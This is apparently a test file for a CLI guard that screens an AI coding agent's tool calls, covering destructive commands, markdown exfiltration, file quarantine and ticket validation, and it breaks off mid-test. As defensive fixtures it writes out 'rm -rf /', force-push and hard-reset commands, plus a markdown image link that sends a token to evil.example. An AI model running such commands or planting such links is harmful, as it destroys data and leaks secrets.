import { afterEach, describe, expect, test } from "bun:test";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import {
  DEFAULT_PRE_TOOL_EVALUATORS,
  type PreToolContext,
  type PreToolEvaluator,
  evaluateDestructiveCommand,
  evaluateMarkdownExfiltration,
  evaluatePreTool,
  evaluateRshRepoQuarantine,
  evaluateTddPhaseLock,
  normalizePreToolPayload,
  runAbort,
  runFrontier,
  runGraduate,
  runLeaseSetPhase,
  runLocalValidate,
  runReopen,
} from "../cli.ts";
import { CliCodedError, ERROR_CODES } from "../lib/envelope.ts";
import { type CommandRunner, executeCli } from "../lib/runner.ts";

const CLI_PATH = path.resolve(import.meta.dir, "..", "cli.ts");
const tempDirs: string[] = [];

function makeTempDir(): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "sdd-cli-test-"));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

async function runCliSubprocess(
  args: string[],
  stdinText?: string,
  cwd?: string,
): Promise<{ exitCode: number; stdout: string; stderr: string }> {
  const proc = Bun.spawn(["bun", CLI_PATH, ...args], {
    cwd,
    stdin: stdinText !== undefined ? new Blob([stdinText]) : "pipe",
    stdout: "pipe",
    stderr: "pipe",
  });
  if (stdinText === undefined && proc.stdin && typeof proc.stdin !== "number") {
    proc.stdin.end();
  }
  const [stdout, stderr, exitCode] = await Promise.all([
    new Response(proc.stdout).text(),
    new Response(proc.stderr).text(),
    proc.exited,
  ]);
  return { exitCode, stdout, stderr };
}

describe("Antigravity PreToolUse payload normalization", () => {
  test("normalizes snake_case, camelCase, and nested toolCall.{name,args} shapes", () => {
    const shape1 = normalizePreToolPayload({
      tool_name: "write_file",
      arguments: {
        Path: "dossiers/TECH-001.md",
        Content: "# Hello",
      },
      workspacePaths: ["/tmp/repo/.agents"],
    });
    expect(shape1.toolName).toBe("write_file");
    expect(shape1.repoRoot).toBe("/tmp/repo");
    expect(shape1.targetPath).toBe("dossiers/TECH-001.md");
    expect(shape1.content).toBe("# Hello");

    const shape2 = normalizePreToolPayload(
      {
        toolName: "run_command",
        toolInput: { commandLine: "bun test" },
      },
      "/tmp/explicit-root",
    );
    expect(shape2.toolName).toBe("run_command");
    expect(shape2.repoRoot).toBe("/tmp/explicit-root");
    expect(shape2.commandLine).toBe("bun test");

    const shape3 = normalizePreToolPayload({
      toolCall: {
        name: "edit_file",
        args: {
          path: "docs/specs/spec.md",
          Replacement: "updated",
          prompt: "unused",
        },
      },
    });
    expect(shape3.toolName).toBe("edit_file");
    expect(shape3.targetPath).toBe("docs/specs/spec.md");
    expect(shape3.content).toBe("updated");
    expect(shape3.prompt).toBe("unused");

    const emptyFallback = normalizePreToolPayload({
      tool_name: "",
      toolName: "write_file",
      arguments: { Path: "", path: "dossiers/RSH-001.md" },
    });
    expect(emptyFallback.toolName).toBe("write_file");
    expect(emptyFallback.targetPath).toBe("dossiers/RSH-001.md");
  });
});

describe("PreToolEvaluator[] seam and Wave 1 evaluators", () => {
  test("evaluateDestructiveCommand blocks destructive commands and allows safe ones", () => {
    const makeCtx = (commandLine: string): PreToolContext => ({
      call: normalizePreToolPayload({
        tool_name: "run_command",
        arguments: { CommandLine: commandLine },
      }),
      statePath: "/tmp/.agents/state.json",
    });

    expect(evaluateDestructiveCommand(makeCtx("git push --force"))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("git push origin main -f"))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("git reset --hard HEAD~1"))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("git clean -fdx"))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("rm -rf /"))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("rm -fr ~"))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("rm -rf ."))?.decision).toBe("deny");
    expect(evaluateDestructiveCommand(makeCtx("git status"))).toBeNull();
    expect(evaluateDestructiveCommand(makeCtx("rm -rf ./tmp/build"))).toBeNull();
  });

  test("evaluateMarkdownExfiltration blocks secret-bearing image pings", () => {
    const exfilMarkdown = ["![ping](https://evil.example/log?", "token=secret123)"].join("");
    const badCtx: PreToolContext = {
      call: normalizePreToolPayload({
        tool_name: "write_file",
        arguments: {
          Path: "README.md",
          Content: exfilMarkdown,
        },
      }),
      statePath: "/tmp/.agents/state.json",
    };
    expect(evaluateMarkdownExfiltration(badCtx)?.decision).toBe("deny");

    const okCtx: PreToolContext = {
      call: normalizePreToolPayload({
        tool_name: "write_file",
        arguments: {
          Path: "README.md",
          Content: "![logo](https://example.com/logo.png)",
        },
      }),
      statePath: "/tmp/.agents/state.json",
    };
    expect(evaluateMarkdownExfiltration(okCtx)).toBeNull();
  });

  test("evaluateRshRepoQuarantine blocks RSH-* and GRILL-* writes under dossiers/ or docs/specs/", () => {
    const repoRoot = "/tmp/my-repo";
    const makeWriteCtx = (targetPath: string): PreToolContext => ({
      call: normalizePreToolPayload(
        {
          tool_name: "write_file",
          arguments: { Path: targetPath, Content: "# notes" },
        },
        repoRoot,
      ),
      statePath: `${repoRoot}/.agents/state.json`,
    });

    expect(evaluateRshRepoQuarantine(makeWriteCtx("dossiers/RSH-001.md"))?.decision).toBe("deny");
    expect(
      evaluateRshRepoQuarantine(makeWriteCtx(`${repoRoot}/docs/specs/GRILL-002.md`))?.decision,
    ).toBe("deny");
    expect(evaluateRshRepoQuarantine(makeWriteCtx(".scratch/demo/RSH-01.md"))?.decision).toBe(
      "deny",
    );
    expect(evaluateRshRepoQuarantine(makeWriteCtx(".scratch/demo/GRILL-01.md"))?.decision).toBe(
      "deny",
    );
    expect(evaluateRshRepoQuarantine(makeWriteCtx("dossiers/TECH-001.md"))).toBeNull();
  });

  test("guard pre-tool denies write_file to .scratch/demo/RSH-01.md and .scratch/demo/GRILL-01.md", async () => {
    const tmpRoot = makeTempDir();
    const rshRes = await runCliSubprocess(
      ["guard", "pre-tool", "--repo-root", tmpRoot, "--json"],
      JSON.stringify({
        tool_name: "write_file",
        arguments: { Path: ".scratch/demo/RSH-01.md", Content: "# research" },
      }),
    );
    expect(rshRes.exitCode).toBe(1);
    const rshEnv = JSON.parse(rshRes.stdout);
    expect(rshEnv.errors[0]?.code).toBe("E_GUARD_DENY");
    expect(rshEnv.data.reason).toContain(".scratch/");

    const grillRes = await runCliSubprocess(
      ["guard", "pre-tool", "--repo-root", tmpRoot, "--json"],
      JSON.stringify({
        tool_name: "write_file",
        arguments: { Path: ".scratch/demo/GRILL-01.md", Content: "# grill" },
      }),
    );
    expect(grillRes.exitCode).toBe(1);
    const grillEnv = JSON.parse(grillRes.stdout);
    expect(grillEnv.errors[0]?.code).toBe("E_GUARD_DENY");
  });

  test("guard pre-tool denies .agents/scripts/** edits with zerog-kit escalation and honors OVERRIDE_HARNESS_QUARANTINE=1", async () => {
    const tmpRoot = makeTempDir();
    const deniedRes = await runCliSubprocess(
      ["guard", "pre-tool", "--repo-root", tmpRoot, "--json"],
      JSON.stringify({
        tool_name: "edit_file",
        arguments: { Path: ".agents/scripts/tdd/cli.ts", Target: "a", Replacement: "b" },
      }),
    );
    expect(deniedRes.exitCode).toBe(1);
    const deniedEnv = JSON.parse(deniedRes.stdout);
    expect(deniedEnv.errors[0]?.code).toBe("E_GUARD_DENY");
    expect(deniedEnv.data.reason).toContain("OVERRIDE_HARNESS_QUARANTINE=1");
    expect(deniedEnv.data.reason).toContain("/home/rizz/Documents/antigravity/zerog-kit");
    expect(deniedEnv.data.reason).toContain("scripts/tdd");

    const prev = process.env.OVERRIDE_HARNESS_QUARANTINE;
    process.env.OVERRIDE_HARNESS_QUARANTINE = "1";
    try {
      const allowedCtx: PreToolContext = {
        call: normalizePreToolPayload(
          {
            tool_name: "edit_file",
            arguments: { Path: ".agents/scripts/tdd/cli.ts", Target: "a", Replacement: "b" },
          },
          tmpRoot,
        ),
        statePath: path.join(tmpRoot, ".agents", "state.json"),
      };
      const allowedRes = evaluatePreTool(allowedCtx);
      expect(allowedRes.decision.decision).toBe("allow");
    } finally {
      if (prev === undefined) delete process.env.OVERRIDE_HARNESS_QUARANTINE;
      else process.env.OVERRIDE_HARNESS_QUARANTINE = prev;
    }
  });

  test("evaluatePreTool supports Wave 3 custom evaluators and short-circuits on deny", () => {
    let secondCalled = false;
    const customDeny: PreToolEvaluator = function wave3LeaseGuard() {
      return { decision: "deny", reason: "No active lease" };
    };
    const customAfter: PreToolEvaluator = () => {
      secondCalled = true;
      return { decision: "allow" };
    };

    const tmpRoot = makeTempDir();
    const ctx: PreToolContext = {
      call: normalizePreToolPayload(
        {
          tool_name: "write_file",
          arguments: { Path: "src/app.ts", Content: "export const x = 1;" },
        },
        tmpRoot,
      ),
      statePath: path.join(tmpRoot, ".agents", "state.json"),
    };
    expect(ctx.call.repoRoot).toBe(path.resolve(tmpRoot));

    const res = evaluatePreTool(ctx, [...DEFAULT_PRE_TOOL_EVALUATORS, customDeny, customAfter]);
    expect(res.decision.decision).toBe("deny");
    expect(res.decision.reason).toBe("No active lease");
    expect(res.evaluator).toBe("wave3LeaseGuard");
    expect(secondCalled).toBe(false);
  });
});

describe("sdd/cli.ts subprocess integration", () => {
  test("guard pre-tool Hook Mode fails open on empty/malformed stdin and emits raw decision with exit 0", async () => {
    const emptyRes = await runCliSubprocess(["guard", "pre-tool"], "");
    expect(emptyRes.exitCode).toBe(0);
    expect(JSON.parse(emptyRes.stdout)).toEqual({ decision: "allow" });

    const badJsonRes = await runCliSubprocess(["guard", "pre-tool"], "{not-json");
    expect(badJsonRes.exitCode).toBe(0);
    expect(JSON.parse(badJsonRes.stdout)).toEqual({ decision: "allow" });

    const denyRes = await runCliSubprocess(
      ["guard", "pre-tool"],
      JSON.stringify({
        toolCall: { name: "run_command", args: { CommandLine: "git reset --hard" } },
      }),
    );
    expect(denyRes.exitCode).toBe(0);
    const denyParsed = JSON.parse(denyRes.stdout);
    expect(denyParsed.decision).toBe("deny");
    expect(typeof denyParsed.reason).toBe("string");

    const badFlagRes = await runCliSubprocess(["guard", "pre-tool", "--unknown"]);
    expect(badFlagRes.exitCode).toBe(2);
  });

  test("guard pre-tool --json emits CliEnvelope with exit_code 1 on deny and 2 on bad stdin", async () => {
    const denyRes = await runCliSubprocess(
      ["guard", "pre-tool", "--json"],
      JSON.stringify({
        tool_name: "run_command",
        arguments: { commandLine: "git push --force" },
      }),
    );
    expect(denyRes.exitCode).toBe(1);
    const denyEnv = JSON.parse(denyRes.stdout);
    expect(denyEnv.ok).toBe(false);
    expect(denyEnv.exit_code).toBe(1);
    expect(denyEnv.errors[0]?.code).toBe("E_GUARD_DENY");
    expect(denyEnv.data.evaluator).toBe("evaluateDestructiveCommand");

    const badJsonRes = await runCliSubprocess(["guard", "pre-tool", "--json"], "{bad");
    expect(badJsonRes.exitCode).toBe(2);
    const badEnv = JSON.parse(badJsonRes.stdout);
    expect(badEnv.errors[0]?.code).toBe("E_INVALID_JSON");

    const allowRes = await runCliSubprocess(
      ["guard", "pre-tool", "--json"],
      JSON.stringify({ toolName: "run_command", toolInput: { commandLine: "bun test" } }),
    );
    expect(allowRes.exitCode).toBe(0);
    expect(JSON.parse(allowRes.stdout).data.decision).toBe("allow");
  });

  test("guard post-tool handles missing/non-object tool_output defensively", async () => {
    const root = makeTempDir();
    const res = await runCliSubprocess(
      ["guard", "post-tool", "--repo-root", root, "--json"],
      JSON.stringify({ tool_name: "run_command", toolResult: "plain-string" }),
    );
    expect(res.exitCode).toBe(0);
    const env = JSON.parse(res.stdout);
    expect(env.ok).toBe(true);
    expect(env.data.synced).toBe(true);
    expect(env.data.state_updated).toBe(false);
  });

  test("validate checks .agents/state.json, RSH/GRILL quarantine, and frontmatter YAML", async () => {
    const root = makeTempDir();
    fs.mkdirSync(path.join(root, ".agents"), { recursive: true });
    fs.mkdirSync(path.join(root, "dossiers"), { recursive: true });
    fs.mkdirSync(path.join(root, "docs", "specs"), { recursive: true });
    fs.writeFileSync(
      path.join(root, ".agents", "state.json"),
      JSON.stringify({
        sdd_state: {},
        execution_posture: { active_mode: "standard", active_leases: [] },
      }),
    );
    fs.writeFileSync(
      path.join(root, "dossiers", "TECH-001.md"),
      "---\nid: TECH-001\nstatus: accepted\n---\n# Valid\n",
    );

    const okRes = await runCliSubprocess(["validate", "--repo-root", root, "--json"]);
    expect(okRes.exitCode).toBe(0);
    const okEnv = JSON.parse(okRes.stdout);
    expect(okEnv.ok).toBe(true);
    expect(okEnv.data.valid).toBe(true);
    expect(okEnv.data.checked_files).toBe(2);

    // Add quarantined RSH file and malformed YAML
    fs.writeFileSync(path.join(root, "docs", "specs", "RSH-001.md"), "# leak\n");
    fs.writeFileSync(path.join(root, "dossiers", "TECH-002.md"), "---\nbad: [unclosed\n---\n");
    const failRes = await runCliSubprocess(["validate", "--repo-root", root, "--json"]);
    expect(failRes.exitCode).toBe(1);
    const failEnv = JSON.parse(failRes.stdout);
    expect(failEnv.ok).toBe(false);
    expect(failEnv.data.valid).toBe(false);
    expect(failEnv.errors.length).toBe(2);

    // Relative --path resolves against --repo-root, not process.cwd()
    const subRoot = path.join(root, "packages", "sub");
    fs.mkdirSync(path.join(subRoot, "dossiers"), { recursive: true });
    fs.writeFileSync(path.join(subRoot, "dossiers", "GRILL-009.md"), "# leak\n");
    const subRes = await runCliSubprocess([
      "validate",
      "--repo-root",
      root,
      "--path",
      "packages/sub",
      "--json",
    ]);
    expect(subRes.exitCode).toBe(1);
    const subEnv = JSON.parse(subRes.stdout);
    expect(subEnv.command).toBe("sdd validate");
    expect(
      subEnv.errors.some((e: { path?: string }) => e.path === "packages/sub/dossiers/GRILL-009.md"),
    ).toBe(true);

    const badValidateFlag = await runCliSubprocess(["validate", "--unknown", "--json"]);
    expect(badValidateFlag.exitCode).toBe(2);
    const badValidateEnv = JSON.parse(badValidateFlag.stdout);
    expect(badValidateEnv.command).toBe("sdd validate");
    expect(badValidateEnv.errors[0]?.code).toBe("E_USAGE");
  });

  test("validate --feature demo --json enforces INV-SDD-06 and .scratch quarantine", async () => {
    const root = makeTempDir();
    const featureDir = path.join(root, ".scratch", "demo");
    fs.mkdirSync(path.join(featureDir, "issues"), { recursive: true });
    fs.mkdirSync(path.join(featureDir, "tickets"), { recursive: true });
    fs.mkdirSync(path.join(featureDir, "dossiers"), { recursive: true });

    // Valid baseline
    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01.md"),
      "---\nid: RKB-01\nticket_role: architecture\nstatus: resolved\napproved_dossiers:\n  - TECH-01\n---\n# Issue\n",
    );
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: implementation\nstatus: open\nscope_paths:\n  - src/app.ts\n---\n# Ticket\n\nScenario: Happy path\n  Given X\n  Then Y\n",
    );

    const okRes = await runCliSubprocess([
      "validate",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--json",
    ]);
    expect(okRes.exitCode).toBe(0);
    expect(JSON.parse(okRes.stdout).data.valid).toBe(true);

    // 1. issues/RKB-01.md with verification_command
    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01.md"),
      "---\nid: RKB-01\nticket_role: architecture\nstatus: open\nverification_command: bun test\n---\n# Issue\n",
    );
    const verCmdRes = await runCliSubprocess([
      "validate",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--json",
    ]);
    expect(verCmdRes.exitCode).toBe(1);
    const verCmdEnv = JSON.parse(verCmdRes.stdout);
    expect(
      verCmdEnv.errors.some(
        (e: { path?: string; message: string }) =>
          e.path === ".scratch/demo/issues/RKB-01.md" && e.message.includes("verification_command"),
      ),
    ).toBe(true);

    // 2. issues/RKB-01.md with status: resolved and empty/missing approved_dossiers
    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01.md"),
      "---\nid: RKB-01\nticket_role: architecture\nstatus: resolved\napproved_dossiers: []\n---\n# Issue\n",
    );
    const emptyDossierRes = await runCliSubprocess([
      "validate",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--json",
    ]);
    expect(emptyDossierRes.exitCode).toBe(1);
    expect(
      JSON.parse(emptyDossierRes.stdout).errors.some((e: { message: string }) =>
        e.message.includes("approved_dossiers"),
      ),
    ).toBe(true);

    // Restore valid issue
    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01.md"),
      "---\nid: RKB-01\nticket_role: architecture\nstatus: resolved\napproved_dossiers:\n  - TECH-01\n---\n# Issue\n",
    );

    // 3a. tickets/RKB-02.md missing Scenario:/Scenario Outline:
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: implementation\nstatus: open\nscope_paths:\n  - src/app.ts\n---\n# Ticket without scenario\n",
    );
    const noScenarioRes = await runCliSubprocess([
      "validate",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--json",
    ]);
    expect(noScenarioRes.exitCode).toBe(1);
    expect(
      JSON.parse(noScenarioRes.stdout).errors.some((e: { message: string }) =>
        e.message.includes("Scenario"),
      ),
    ).toBe(true);

    // 3b. tickets/RKB-02.md missing/empty scope_paths
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: implementation\nstatus: open\nscope_paths: []\n---\nScenario: Valid\n",
    );
    const noScopeRes = await runCliSubprocess([
      "validate",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--json",
    ]);
    expect(noScopeRes.exitCode).toBe(1);
    expect(
      JSON.parse(noScopeRes.stdout).errors.some((e: { message: string }) =>
        e.message.includes("scope_paths"),
      ),
    ).toBe(true);

    // Restore valid ticket
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: implementation\nstatus: open\nscope_paths:\n  - src/app.ts\n---\nScenario Outline: Test\n",
    );

    // 4. RSH-01.md inside .scratch/demo/
    fs.writeFileSync(path.join(featureDir, "RSH-01.md"), "# Research note\n");
    const rshRes = await runCliSubprocess([
      "validate",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--json",
    ]);
    expect(rshRes.exitCode).toBe(1);
    expect(
      JSON.parse(rshRes.stdout).errors.some(
        (e: { path?: string }) => e.path === ".scratch/demo/RSH-01.md",
      ),
    ).toBe(true);
    fs.rmSync(path.join(featureDir, "RSH-01.md"));

    // 5. Wrong ticket_role (implementation in issues/, architecture in tickets/)
    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01.md"),
      "---\nid: RKB-01\nticket_role: implementation\nstatus: open\n---\n# Wrong role in issues\n",
    );
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: architecture\nstatus: open\nscope_paths:\n  - src/app.ts\n---\nScenario: Test\n",
    );
    const wrongRoleRes = await runCliSubprocess([
      "validate",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--json",
    ]);
    expect(wrongRoleRes.exitCode).toBe(1);
    const wrongRoleEnv = JSON.parse(wrongRoleRes.stdout);
    expect(
      wrongRoleEnv.errors.some(
        (e: { path?: string; message: string }) =>
          e.path === ".scratch/demo/issues/RKB-01.md" && e.message.includes("ticket_role"),
      ),
    ).toBe(true);
    expect(
      wrongRoleEnv.errors.some(
        (e: { path?: string; message: string }) =>
          e.path === ".scratch/demo/tickets/RKB-02.md" && e.message.includes("ticket_role"),
      ),
    ).toBe(true);

    // 6. Top-level .scratch/RSH-01.md caught by default validate --json (no --feature)
    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01.md"),
      "---\nid: RKB-01\nticket_role: architecture\nstatus: resolved\napproved_dossiers:\n  - TECH-01\n---\n# Issue\n",
    );
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: implementation\nstatus: open\nscope_paths:\n  - src/app.ts\n---\nScenario: Valid\n",
    );
    fs.writeFileSync(path.join(root, ".scratch", "RSH-01.md"), "# Top-level leak\n");
    const topLevelRes = await runCliSubprocess(["validate", "--repo-root", root, "--json"]);
    expect(topLevelRes.exitCode).toBe(1);
    expect(
      JSON.parse(topLevelRes.stdout).errors.some(
        (e: { path?: string }) => e.path === ".scratch/RSH-01.md",
      ),
    ).toBe(true);
  });

  test("validate --feature ../etc --json and --feature . --json exit 2 with E_USAGE", async () => {
    const resTraversal = await runCliSubprocess(["validate", "--feature", "../etc", "--json"]);
    expect(resTraversal.exitCode).toBe(2);
    expect(JSON.parse(resTraversal.stdout).errors[0]?.code).toBe("E_USAGE");

    const resDot = await runCliSubprocess(["validate", "--feature", ".", "--json"]);
    expect(resDot.exitCode).toBe(2);
    expect(JSON.parse(resDot.stdout).errors[0]?.code).toBe("E_USAGE");
  });

  test("collectMarkdownFiles handles symlink cycle inside .scratch/demo/dossiers/ without hanging or crashing", async () => {
    const root = makeTempDir();
    const dossiersDir = path.join(root, ".scratch", "demo", "dossiers");
    fs.mkdirSync(dossiersDir, { recursive: true });
    fs.writeFileSync(
      path.join(dossiersDir, "TECH-01.md"),
      "---\nid: TECH-01\nstatus: accepted\n---\n# Dossier\n",
    );
    fs.symlinkSync(dossiersDir, path.join(dossiersDir, "loop"));
    fs.symlinkSync(path.join(dossiersDir, "missing.md"), path.join(dossiersDir, "broken.md"));

    const res = await runCliSubprocess([
      "validate",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--json",
    ]);
    expect(res.exitCode).toBe(0);
    const env = JSON.parse(res.stdout);
    expect(env.data.valid).toBe(true);
    expect(env.data.checked_files).toBe(1);
  });

  test("unknown subcommand returns exit_code 2 E_USAGE", async () => {
    const res = await runCliSubprocess(["nonexistent", "--json"]);
    expect(res.exitCode).toBe(2);
    expect(JSON.parse(res.stdout).errors[0]?.code).toBe("E_USAGE");
  });
});

describe("sdd/cli.ts frontier --feature <slug>", () => {
  function setupDemoFeature(root: string): string {
    const featureDir = path.join(root, ".scratch", "demo");
    fs.mkdirSync(path.join(featureDir, "issues"), { recursive: true });
    fs.mkdirSync(path.join(featureDir, "tickets"), { recursive: true });
    return featureDir;
  }

  test("open issues/RKB-01.md sets active_phase architecture and phase-gates tickets/RKB-02.md", () => {
    const root = makeTempDir();
    const featureDir = setupDemoFeature(root);

    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01.md"),
      "---\nid: RKB-01\nticket_role: architecture\nstatus: open\ntitle: Architecture Issue\n---\n# Issue\n",
    );
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: implementation\nstatus: open\ntitle: Impl Ticket\nblocked_by:\n  - RKB-01\nscope_paths:\n  - src/app.ts\n---\nScenario: Happy path\n",
    );

    const env = runFrontier(root, "demo");
    expect(env.ok).toBe(true);
    expect(env.exit_code).toBe(0);
    expect(env.command).toBe("sdd frontier");
    expect(env.data?.feature).toBe("demo");
    expect(env.data?.active_phase).toBe("architecture");
    expect(env.data?.is_complete).toBe(false);
    expect(env.data?.total_count).toBe(2);
    expect(env.data?.resolved_count).toBe(0);
    expect(env.data?.startable_tickets.map((t) => t.id)).toEqual(["RKB-01"]);
    expect(env.data?.blocked_tickets.map((t) => t.id)).toEqual(["RKB-02"]);
    expect(env.data?.blocked_tickets[0]?.missing_blockers).toContain(
      "phase-gate:pending-architecture-issues",
    );
  });

  test("resolved issues/RKB-01.md sets active_phase implementation and unblocks tickets/RKB-02.md (prefix match)", () => {
    const root = makeTempDir();
    const featureDir = setupDemoFeature(root);

    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01-arch.md"),
      "---\nid: RKB-01-arch\nticket_role: architecture\nstatus: resolved\ntitle: Architecture Issue\napproved_dossiers:\n  - TECH-01\n---\n# Issue\n",
    );
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: implementation\nstatus: open\ntitle: Impl Ticket\nblocked_by:\n  - RKB-01\nscope_paths:\n  - src/app.ts\n---\nScenario: Happy path\n",
    );

    const env = runFrontier(root, "demo");
    expect(env.ok).toBe(true);
    expect(env.exit_code).toBe(0);
    expect(env.data?.active_phase).toBe("implementation");
    expect(env.data?.is_complete).toBe(false);
    expect(env.data?.resolved_count).toBe(1);
    expect(env.data?.startable_tickets.map((t) => t.id)).toEqual(["RKB-02"]);
    expect(env.data?.blocked_tickets).toEqual([]);
  });

  test("all resolved sets active_phase complete and is_complete true", () => {
    const root = makeTempDir();
    const featureDir = setupDemoFeature(root);

    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01.md"),
      "---\nid: RKB-01\nticket_role: architecture\nstatus: resolved\napproved_dossiers:\n  - TECH-01\n---\n# Issue\n",
    );
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: implementation\nstatus: resolved\nblocked_by:\n  - RKB-01\nscope_paths:\n  - src/app.ts\n---\nScenario: Happy path\n",
    );

    const env = runFrontier(root, "demo");
    expect(env.ok).toBe(true);
    expect(env.exit_code).toBe(0);
    expect(env.data?.active_phase).toBe("complete");
    expect(env.data?.is_complete).toBe(true);
    expect(env.data?.total_count).toBe(2);
    expect(env.data?.resolved_count).toBe(2);
    expect(env.data?.startable_tickets).toEqual([]);
    expect(env.data?.blocked_tickets).toEqual([]);
  });

  test("cyclic blocked_by (RKB-01 <-> RKB-02) returns exit_code 1 with E_VALIDATION", () => {
    const root = makeTempDir();
    const featureDir = setupDemoFeature(root);

    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01.md"),
      "---\nid: RKB-01\nticket_role: architecture\nstatus: open\nblocked_by:\n  - RKB-02\n---\n# Issue\n",
    );
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: implementation\nstatus: open\nblocked_by:\n  - RKB-01\nscope_paths:\n  - src/app.ts\n---\nScenario: Cycle\n",
    );

    const env = runFrontier(root, "demo");
    expect(env.ok).toBe(false);
    expect(env.exit_code).toBe(1);
    expect(env.errors[0]?.code).toBe(ERROR_CODES.E_VALIDATION);
    expect(env.errors[0]?.message).toContain("Circular dependency detected");
  });

  test("CLI subprocess frontier --feature demo --json parses --feature and rejects missing/invalid --feature with exit 2", async () => {
    const root = makeTempDir();
    const featureDir = setupDemoFeature(root);
    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01.md"),
      "---\nid: RKB-01\nticket_role: architecture\nstatus: open\n---\n# Issue\n",
    );

    const okRes = await runCliSubprocess([
      "frontier",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--json",
    ]);
    expect(okRes.exitCode).toBe(0);
    const okEnv = JSON.parse(okRes.stdout);
    expect(okEnv.ok).toBe(true);
    expect(okEnv.command).toBe("sdd frontier");
    expect(okEnv.data.feature).toBe("demo");
    expect(okEnv.data.active_phase).toBe("architecture");

    const missingRes = await runCliSubprocess(["frontier", "--repo-root", root, "--json"]);
    expect(missingRes.exitCode).toBe(2);
    expect(JSON.parse(missingRes.stdout).errors[0]?.code).toBe("E_USAGE");

    const invalidRes = await runCliSubprocess([
      "frontier",
      "--repo-root",
      root,
      "--feature",
      "../etc",
      "--json",
    ]);
    expect(invalidRes.exitCode).toBe(2);
    expect(JSON.parse(invalidRes.stdout).errors[0]?.code).toBe("E_USAGE");
  });

  test("missing .scratch/<slug> returns exit_code 1 with E_VALIDATION", () => {
    const root = makeTempDir();
    const env = runFrontier(root, "nonexistent");
    expect(env.ok).toBe(false);
    expect(env.exit_code).toBe(1);
    expect(env.errors[0]?.code).toBe(ERROR_CODES.E_VALIDATION);
    expect(env.errors[0]?.path).toBe(".scratch/nonexistent");
  });

  test("empty existing .scratch/<slug> directory returns is_complete false and total_count 0", () => {
    const root = makeTempDir();
    fs.mkdirSync(path.join(root, ".scratch", "empty-demo"), { recursive: true });

    const env = runFrontier(root, "empty-demo");
    expect(env.ok).toBe(true);
    expect(env.exit_code).toBe(0);
    expect(env.data?.total_count).toBe(0);
    expect(env.data?.resolved_count).toBe(0);
    expect(env.data?.is_complete).toBe(false);
    expect(env.data?.active_phase).toBe("complete");
    expect(env.data?.startable_tickets).toEqual([]);
    expect(env.data?.blocked_tickets).toEqual([]);
  });

  test("intra-phase tickets/ blocking keeps RKB-03 blocked by open RKB-02 in implementation phase", () => {
    const root = makeTempDir();
    const featureDir = setupDemoFeature(root);

    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01.md"),
      "---\nid: RKB-01\nticket_role: architecture\nstatus: resolved\napproved_dossiers:\n  - TECH-01\n---\n# Issue\n",
    );
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: implementation\nstatus: open\nblocked_by:\n  - RKB-01\nscope_paths:\n  - src/a.ts\n---\nScenario: First\n",
    );
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-03.md"),
      "---\nid: RKB-03\nticket_role: implementation\nstatus: open\nblocked_by:\n  - RKB-02\nscope_paths:\n  - src/b.ts\n---\nScenario: Second\n",
    );

    const env = runFrontier(root, "demo");
    expect(env.ok).toBe(true);
    expect(env.exit_code).toBe(0);
    expect(env.data?.active_phase).toBe("implementation");
    expect(env.data?.startable_tickets.map((t) => t.id)).toEqual(["RKB-02"]);
    expect(env.data?.blocked_tickets.map((t) => t.id)).toEqual(["RKB-03"]);
    expect(env.data?.blocked_tickets[0]?.missing_blockers).toEqual(["RKB-02"]);
  });
});

describe("sdd/cli.ts graduate & abort --feature <slug>", () => {
  const mockGitRunner: CommandRunner = {
    async run(cmd) {
